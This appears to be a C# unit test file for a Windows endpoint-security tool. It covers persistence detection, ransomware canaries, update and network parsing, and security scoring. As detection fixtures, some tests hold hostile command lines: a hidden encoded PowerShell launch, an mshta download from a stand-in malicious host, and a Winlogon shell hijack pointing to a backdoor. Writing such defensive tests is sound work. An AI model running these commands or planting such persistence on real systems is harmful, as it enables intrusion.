using AegisGuard.Core.Abstractions;
using AegisGuard.Core.Models;
using AegisGuard.Core.Services;
using Xunit;

namespace AegisGuard.Core.Tests;

public sealed class SecurityEngineTests
{
    private sealed class FakeShellRunner : IShellRunner
    {
        public bool IsWindows => false;
        public bool IsElevated => true;
        public Task<ShellResult> RunPowerShellAsync(string script, TimeSpan? timeout = null, CancellationToken ct = default) =>
            Task.FromResult(new ShellResult(0, string.Empty, string.Empty));
        public Task<ShellResult> RunProcessAsync(string fileName, string arguments, TimeSpan? timeout = null, CancellationToken ct = default) =>
            Task.FromResult(new ShellResult(0, string.Empty, string.Empty));
    }

    [Fact]
    public void FootholdAnalyzer_FlagsObfuscatedPowerShellAsCritical()
    {
        var analyzer = new FootholdRiskAnalyzer();
        var item = new FootholdItem
        {
            Category = FootholdCategory.ScheduledTask,
            Name = "WindowsTelemetryUpdater",
            Location = "\\",
            CommandLine = @"powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA==",
            IsSigned = false
        };

        var analyzed = analyzer.Analyze(item);

        Assert.Equal(RiskLevel.Critical, analyzed.RiskLevel);
        Assert.True(analyzed.RiskScore >= 75);
        Assert.Contains(analyzed.RiskReasons, r => r.Contains("PowerShell", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void FootholdAnalyzer_FlagsDoubleExtensionInTempDirectoryAsCritical()
    {
        var analyzer = new FootholdRiskAnalyzer();
        var item = new FootholdItem
        {
            Category = FootholdCategory.RegistryRun,
            Name = "InvoiceViewer",
            Location = @"HKCU:\Software\Microsoft\Windows\CurrentVersion\Run",
            CommandLine = @"C:\Users\Alice\AppData\Local\Temp\invoice.pdf.exe",
            IsSigned = false
        };

        var analyzed = analyzer.Analyze(item);

        Assert.Equal(RiskLevel.Critical, analyzed.RiskLevel);
        Assert.Contains(analyzed.RiskReasons, r => r.Contains("Double-extension", StringComparison.OrdinalIgnoreCase));
        Assert.Contains(analyzed.RiskReasons, r => r.Contains("staging directory", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void FootholdAnalyzer_FlagsWmiSubscriptionAndBaselineDrift()
    {
        var analyzer = new FootholdRiskAnalyzer();
        var item = new FootholdItem
        {
            Category = FootholdCategory.WmiSubscription,
            Name = "UpdaterConsumer",
            Location = @"root\subscription:CommandLineEventConsumer",
            CommandLine = @"mshta.exe https://malicious.example/stage.hta",
            IsSigned = false
        };

        var baseline = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "known-good-id" };
        var analyzed = analyzer.Analyze(item, baseline);

        Assert.True(analyzed.IsNewSinceBaseline);
        Assert.Equal(RiskLevel.Critical, analyzed.RiskLevel);
        Assert.Contains(analyzed.RiskReasons, r => r.Contains("WMI", StringComparison.OrdinalIgnoreCase));
        Assert.Contains(analyzed.RiskReasons, r => r.Contains("NEW persistence foothold", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void FootholdAnalyzer_MarksSignedSystemBinaryAsClean()
    {
        var analyzer = new FootholdRiskAnalyzer();
        var item = new FootholdItem
        {
            Category = FootholdCategory.RegistryRun,
            Name = "SecurityHealth",
            Location = @"HKLM:\Software\Microsoft\Windows\CurrentVersion\Run",
            CommandLine = "\"C:\\Windows\\System32\\SecurityHealthSystray.exe\"",
            FilePath = @"C:\Windows\System32\SecurityHealthSystray.exe",
            Publisher = "Microsoft Windows",
            IsSigned = true
        };

        var analyzed = analyzer.Analyze(item);

        Assert.Equal(RiskLevel.Clean, analyzed.RiskLevel);
        Assert.Equal(0, analyzed.RiskScore);
    }

    [Fact]
    public void FootholdAnalyzer_DetectsWinlogonHijackVsStandardShell()
    {
        var analyzer = new FootholdRiskAnalyzer();

        var normal = analyzer.Analyze(new FootholdItem
        {
            Category = FootholdCategory.Winlogon,
            Name = "Shell",
            Location = @"HKLM:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon",
            CommandLine = "explorer.exe",
            IsSigned = true
        });
        Assert.Equal(RiskLevel.Clean, normal.RiskLevel);

        var hijacked = analyzer.Analyze(new FootholdItem
        {
            Category = FootholdCategory.Winlogon,
            Name = "Shell",
            Location = @"HKLM:\Software\Microsoft\Windows NT\CurrentVersion\Winlogon",
            CommandLine = @"explorer.exe, C:\Users\Public\backdoor.exe",
            IsSigned = false
        });
        Assert.Equal(RiskLevel.Critical, hijacked.RiskLevel);
    }

    [Fact]
    public async Task RansomwareCanaryService_DetectsRealTimeModificationAndDeletion()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"aegis_test_{Guid.NewGuid():N}");
        var canaryDir = Path.Combine(tempRoot, "Docs");
        var dataDir = Path.Combine(tempRoot, "Data");
        Directory.CreateDirectory(canaryDir);
        Directory.CreateDirectory(dataDir);

        try
        {
            var store = new JsonIncidentStore(dataDir);
            using var service = new RansomwareCanaryService(new FakeShellRunner(), store);

            var alertTcs = new TaskCompletionSource<CanaryAlert>(TaskCreationOptions.RunContinuationsAsynchronously);
            service.AlertRaised += (_, alert) => alertTcs.TrySetResult(alert);

            var deployed = await service.DeployCanariesAsync([canaryDir]);
            Assert.Single(deployed);
            Assert.True(service.IsMonitoring);
            Assert.Equal(CanaryStatus.Armed, deployed[0].Status);

            // Simulate ransomware encrypting the canary file
            await File.WriteAllTextAsync(deployed[0].FilePath, "ENCRYPTED_BY_TEST_RANSOMWARE_PAYLOAD");

            var completed = await Task.WhenAny(alertTcs.Task, Task.Delay(TimeSpan.FromSeconds(4)));
            Assert.Same(alertTcs.Task, completed);

            var alert = await alertTcs.Task;
            Assert.Equal(RiskLevel.Critical, alert.Severity);
            Assert.Equal(deployed[0].FilePath, alert.FilePath);

            // Verify integrity explicitly also reports Compromised
            var verified = await service.VerifyIntegrityAsync();
            Assert.Equal(CanaryStatus.Compromised, verified[0].Status);
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public void WingetUpdaterService_ParsesOutdatedAppsTableAccurately()
    {
        const string sampleOutput = """
            Name                        Id                        Version      Available    Source
            --------------------------------------------------------------------------------------
            Google Chrome               Google.Chrome             130.0.6723   131.0.6778   winget
            7-Zip 24.08 (x64)           7zip.7zip                 24.08        24.09        winget
            Visual Studio Code          Microsoft.VisualStudioCode 1.94.0      1.95.3       winget
            3 upgrades available.
            """;

        var apps = WingetUpdaterService.ParseWingetUpgradeTable(sampleOutput);

        Assert.Equal(3, apps.Count);
        Assert.Equal("Google.Chrome", apps[0].Id);
        Assert.Equal("130.0.6723", apps[0].InstalledVersion);
        Assert.Equal("131.0.6778", apps[0].AvailableVersion);
        Assert.Equal("7zip.7zip", apps[1].Id);
    }

    [Fact]
    public void NetworkInspector_ParsesArpOutputAndTagsGateway()
    {
        const string arpSample = """
            Interface: 192.168.1.42 --- 0x8
              Internet Address      Physical Address      Type
              192.168.1.1           aa-bb-cc-dd-ee-01     dynamic
              192.168.1.15          11-22-33-44-55-66     dynamic
              192.168.1.255         ff-ff-ff-ff-ff-ff     static
              224.0.0.22            01-00-5e-00-00-16     static
            """;

        var devices = WindowsNetworkInspectorService.ParseArpTable(arpSample, "192.168.1.1");

        Assert.Equal(2, devices.Count);
        Assert.True(devices[0].IsGateway);
        Assert.Equal("192.168.1.1", devices[0].IpAddress);
        Assert.Equal("AA:BB:CC:DD:EE:01", devices[0].MacAddress);
    }

    [Fact]
    public void DnsShield_MatchesCloudflareMalwareAndQuad9()
    {
        const string cfJson = """{"AdapterName":"Wi-Fi","DnsServers":["1.1.1.2","1.0.0.2"],"NetworkProtectionEnabled":true}""";
        var cfStatus = WindowsDnsShieldService.ParseStatusJson(cfJson);

        Assert.True(cfStatus.IsProtected);
        Assert.Equal("cloudflare-malware", cfStatus.ActiveProfileId);

        const string quad9Json = """{"AdapterName":"Ethernet","DnsServers":["9.9.9.9"],"NetworkProtectionEnabled":false}""";
        var q9Status = WindowsDnsShieldService.ParseStatusJson(quad9Json);

        Assert.True(q9Status.IsProtected);
        Assert.Equal("quad9", q9Status.ActiveProfileId);
    }

    [Fact]
    public void SecurityPostureCalculator_DropsToCriticalOnCanaryTrip()
    {
        var calc = new SecurityPostureCalculator();
        var defender = new DefenderStatus
        {
            IsAvailable = true,
            RealTimeProtectionEnabled = true,
            AntivirusEnabled = true,
            PuaProtectionEnabled = true,
            ControlledFolderAccessEnabled = true,
            FirewallDomainEnabled = true,
            FirewallPrivateEnabled = true,
            FirewallPublicEnabled = true
        };

        var healthy = calc.Calculate(
            defender,
            Array.Empty<FootholdItem>(),
            [new CanaryFile { Status = CanaryStatus.Armed }],
            Array.Empty<CanaryAlert>(),
            canaryMonitoringActive: true,
            new DnsShieldStatus { IsProtected = true },
            Array.Empty<OutdatedApp>());

        Assert.Equal(100, healthy.Score);
        Assert.Equal(ProtectionState.Protected, healthy.State);

        var tripped = calc.Calculate(
            defender,
            Array.Empty<FootholdItem>(),
            [new CanaryFile { Status = CanaryStatus.Compromised }],
            [new CanaryAlert { Severity = RiskLevel.Critical, Acknowledged = false }],
            canaryMonitoringActive: true,
            new DnsShieldStatus { IsProtected = true },
            Array.Empty<OutdatedApp>());

        Assert.Equal(ProtectionState.Critical, tripped.State);
        Assert.True(tripped.Score < 55);
    }

    [Fact]
    public async Task JsonIncidentStore_ExportsValidHtmlAndJsonReports()
    {
        var tempDir = Path.Combine(Path.GetTempPath(), $"aegis_report_{Guid.NewGuid():N}");
        try
        {
            var store = new JsonIncidentStore(tempDir);
            await store.RecordAsync(new IncidentEvent
            {
                Module = "Smart Scan",
                Severity = RiskLevel.Clean,
                Title = "Test scan completed",
                Details = "All shields green."
            });

            var incidents = await store.GetRecentAsync();
            Assert.Single(incidents);

            var posture = new SecurityPosture { Score = 96, State = ProtectionState.Protected, Headline = "This Computer Is Protected" };
            var htmlPath = await store.ExportHtmlReportAsync(posture, Array.Empty<FootholdItem>(), Array.Empty<CanaryFile>(), incidents);
            var jsonPath = await store.ExportJsonReportAsync(posture, Array.Empty<FootholdItem>(), Array.Empty<CanaryFile>(), incidents);

            Assert.True(File.Exists(htmlPath));
            Assert.True(File.Exists(jsonPath));

            var html = await File.ReadAllTextAsync(htmlPath);
            Assert.Contains("AegisGuard Endpoint Security", html);
            Assert.Contains("Score: 96/100", html);
        }
        finally
        {
            try { Directory.Delete(tempDir, recursive: true); } catch { }
        }
    }
}
